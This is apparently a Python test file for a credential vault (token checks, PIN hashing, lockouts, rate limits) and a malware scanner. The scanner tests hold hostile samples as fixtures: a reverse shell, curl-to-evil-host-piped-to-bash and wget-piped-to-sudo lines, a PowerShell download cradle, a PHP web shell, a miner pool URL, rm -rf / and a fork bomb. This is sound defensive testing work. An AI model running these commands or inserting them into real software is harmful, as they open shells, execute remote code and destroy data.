"""Offline tests for vault.py (credentials/PIN/limits) and threat_scan.py (malware)."""
import os, sys, base64
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
import vault, threat_scan as ts

P = F = 0
def t(name, cond):
    global P, F
    if cond: P += 1
    else: F += 1; print("  [FAIL]", name)

# ── token / key validation ───────────────────────────────────────────────
good = "ghp_" + "a1B2c3D4e5" * 4
t("classic PAT ok", vault.validate_github_token(good)[0])
t("fine-grained PAT ok", vault.validate_github_token("github_pat_" + "A1b2_" * 12)[0])
t("quotes stripped", vault.validate_github_token(f'"{good}"')[0])
t("newline injection rejected", not vault.validate_github_token(good + "\nX-Evil: 1")[0])
t("space rejected", not vault.validate_github_token(good[:10] + " " + good[10:])[0])
t("zero-width rejected", not vault.validate_github_token(good[:10] + "\u200b" + good[10:])[0])
t("garbage rejected", not vault.validate_github_token("hello-world-not-a-token-at-all")[0])
t("empty rejected", not vault.validate_github_token("")[0] and not vault.validate_github_token(None)[0])
t("ai key ok", vault.validate_ai_key("gsk_" + "x" * 40)[0])
t("ai key short", not vault.validate_ai_key("abc")[0])
t("ai key control", not vault.validate_ai_key("k" * 20 + "\r\nHost: x")[0])
t("ai key non-ascii", not vault.validate_ai_key("é" * 20)[0])
t("mask hides middle", vault.mask(good) == "••••" + good[-4:] and good[5:20] not in vault.mask(good))
t("mask short fully hidden", vault.mask("abcd") == "••••••••")

# ── AI key vault ─────────────────────────────────────────────────────────
u = {"ai_provider": "groq", "ai_key": "KEY-GROQ-12345", "ai_model": "m1"}
t("legacy key migrated", "groq" in vault.ai_vault(u))
vault.ai_vault_put(u, "openai", "KEY-OPENAI-1234", "gpt-x")
t("put activates", u["ai_provider"] == "openai" and u["ai_key"] == "KEY-OPENAI-1234")
t("both saved", set(vault.ai_vault(u)) == {"groq", "openai"})
t("switch back w/o retyping", vault.ai_vault_activate(u, "groq") and u["ai_key"] == "KEY-GROQ-12345" and u["ai_model"] == "m1")
t("switch unknown fails", not vault.ai_vault_activate(u, "nope"))
t("remove active falls back", vault.ai_vault_remove(u, "groq") and u["ai_provider"] == "openai")
t("remove last clears", vault.ai_vault_remove(u, "openai") and u["ai_key"] is None and u["ai_provider"] is None)
t("remove missing", not vault.ai_vault_remove(u, "openai"))
u2 = {"ai_keys": {"x": {"key": ""}, "y": "junk", "z": {"key": "k"}}}
t("vault cleans bad entries", list(vault.ai_vault(u2)) == ["z"])

# ── PIN ──────────────────────────────────────────────────────────────────
t("pin format", vault.valid_pin_format("1234") and vault.valid_pin_format("123456789012")
  and not vault.valid_pin_format("123") and not vault.valid_pin_format("12a4") and not vault.valid_pin_format(""))
h = vault.hash_pin("4821")
t("hash not plaintext", "4821" not in h and h.startswith("scrypt$"))
t("hash salted", vault.hash_pin("4821") != h)
t("verify ok", vault.verify_pin("4821", h) and not vault.verify_pin("4822", h))
t("verify garbage hash safe", not vault.verify_pin("1", "junk") and not vault.verify_pin("1", None))
u = {"pin_hash": h}
now = 1000.0
t("no pin", vault.pin_attempt({}, "1", now)[0] == "no_pin")
for i in range(4):
    r = vault.pin_attempt(u, "0000", now)
t("4 fails still just 'bad'", r[0] == "bad" and r[1] == 1)
r = vault.pin_attempt(u, "0000", now)
t("5th fail locks 60s", r == ("locked", 60))
t("locked even with right pin", vault.pin_attempt(u, "4821", now + 10)[0] == "locked")
t("unlocks after wait", vault.pin_attempt(u, "4821", now + 61)[0] == "ok" and u["pin_fails"] == 0)
t("lock escalates", vault.pin_lock_seconds(6) == 300 and vault.pin_lock_seconds(9) == 3600)

# ── rate limiter / failure tracker ───────────────────────────────────────
rl = vault.RateLimiter(3, 10)
t("rl allows 3", all(rl.allow("a", now=i) for i in range(3)))
t("rl blocks 4th", not rl.allow("a", now=3))
t("rl per-key", rl.allow("b", now=3))
t("rl window slides", rl.allow("a", now=11))
ft = vault.FailureTracker(3, 60, 100)
t("ft not locked", ft.locked_for("u", now=0) == 0)
ft.fail("u", now=0); ft.fail("u", now=1)
t("ft third failure locks", ft.fail("u", now=2) == 100 and ft.locked_for("u", now=3) > 0)
t("ft lock expires", ft.locked_for("u", now=200) == 0)
ft.fail("v", now=0); ft.success("v"); ft.fail("v", now=1); ft.fail("v", now=2)
t("ft success resets", ft.locked_for("v", now=3) == 0)

# ── threat scanner ───────────────────────────────────────────────────────
def sc(path, data, deep=True): return ts.scan_threats(path, data if isinstance(data, bytes) else data.encode(), deep)
def has(f, label): return any(label.lower() in x["label"].lower() for x in f)
PE = b"MZ\x90\x00\x03\x00\x00\x00\x04\x00\x00\x00\xff\xff\x00\x00" + b"\x00" * 40
t("PE detected", has(sc("setup.bin", PE), "executable"))
t("PE disguised as png = critical", sc("logo.png", PE)[0]["severity"] == "critical" and has(sc("logo.png", PE), "disguised"))
t("ELF detected", has(sc("tool", b"\x7fELF\x02\x01\x01" + b"\0" * 30), "executable"))
t("text starting with MZ not flagged", not sc("notes.txt", "MZ is a prefix in my notes\n"))
t(".exe flagged by name", has(sc("a.exe", b"hello"), "risky"))
t("nested zip flagged", has(sc("data/inner.zip", b"PK\x03\x04" + b"\0" * 30), "nested"))
t("clean python ok", sc("app.py", "import os\nprint('hi')\nsubprocess.run(['ls'])\n") == [])
t("clean README ok", sc("README.md", "# Title\nRun `curl -sS https://example.com/x.json -o x.json`.\n") == [])
bad = {
 "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1": "reverse shell",
 "curl http://evil.sh/x | bash": "download-and-execute",
 "wget -qO- http://e/x.sh | sudo sh": "download-and-execute",
 "powershell -enc " + "A" * 40: "encoded powershell",
 "IEX (New-Object Net.WebClient).DownloadString('http://e/x')": "powershell",
 "eval(base64_decode('abc'))": "obfuscated eval",
 "exec(base64.b64decode(payload))": "obfuscated exec",
 "<?php @eval($_POST['x']); ?>": "web shell",
 "pool = 'stratum+tcp://pool.minexmr.com:4444'": "miner",
 "rm -rf / --no-preserve-root": "destructive",
 ":(){ :|:& };:": "fork bomb",
 '{"scripts": {"postinstall": "curl http://e/x | sh"}}': "install hook",
 "x = String.fromCharCode(" + ",".join(["65"] * 35) + ")": "fromCharCode",
 "echo hi # \u202e hidden": "trojan source",
}
for code, label in bad.items():
    t(f"detects {label}", has(sc("x/payload.txt", code), label.split()[0]) or has(sc("x/payload.txt", code), label))
wf = "on: pull_request_target\njobs:\n  b:\n    steps:\n      - uses: actions/checkout@v4\n        with:\n          ref: ${{ github.event.pull_request.head.sha }}\n"
t("pull_request_target flagged", has(sc(".github/workflows/ci.yml", wf), "pull_request_target"))
inj = "jobs:\n  b:\n    steps:\n      - run: echo \"${{ github.event.issue.title }}\"\n"
t("workflow script injection flagged", has(sc(".github/workflows/x.yaml", inj), "script injection"))
t("same text outside workflows not flagged as injection", not has(sc("docs/x.md", inj), "script injection"))
safe_wf = "on: push\njobs:\n  b:\n    steps:\n      - run: echo ${{ github.sha }}\n"
t("safe workflow ok", sc(".github/workflows/ci.yml", safe_wf) == [])
t("deep=False skips content", sc("x.txt", "bash -i >& /dev/tcp/1.1.1.1/1", deep=False) == [])
t("snippets never echo code", all("/dev/tcp" not in f["snippet"] for f in sc("x.txt", "bash -i >& /dev/tcp/1.1.1.1/1")))
t("head_from_b64", ts.head_from_b64(base64.b64encode(PE).decode()).startswith(b"MZ"))
t("worst()", ts.worst([{"severity": "medium"}, {"severity": "critical"}]) == "critical")

print(f"{P} passed, {F} failed")
sys.exit(1 if F else 0)
